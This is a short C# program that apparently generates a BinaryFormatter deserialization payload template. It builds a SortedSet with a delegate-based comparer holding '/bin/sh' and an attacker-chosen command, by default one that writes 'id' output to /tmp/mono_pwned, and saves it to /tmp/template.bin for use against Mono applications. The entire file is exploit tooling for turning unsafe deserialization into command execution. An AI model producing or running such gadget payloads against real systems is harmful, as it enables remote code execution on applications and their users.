using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.Serialization.Formatters.Binary;

class TemplateGen {
    static void Main(string[] args) {
        string cmd = args.Length > 0 ? args[0] : "-c id > /tmp/mono_pwned 2>&1";
        var d = new Comparison<string>(String.Compare);
        var comp = Comparer<string>.Create(d);
        var set = new SortedSet<string>(comp);
        set.Add("/bin/sh");
        set.Add(cmd);
        var bf = new BinaryFormatter();
        using (var ms = new MemoryStream()) {
            bf.Serialize(ms, set);
            File.WriteAllBytes("/tmp/template.bin", ms.ToArray());
            Console.WriteLine("[+] template.bin " + ms.Length + " bytes");
        }
    }
}
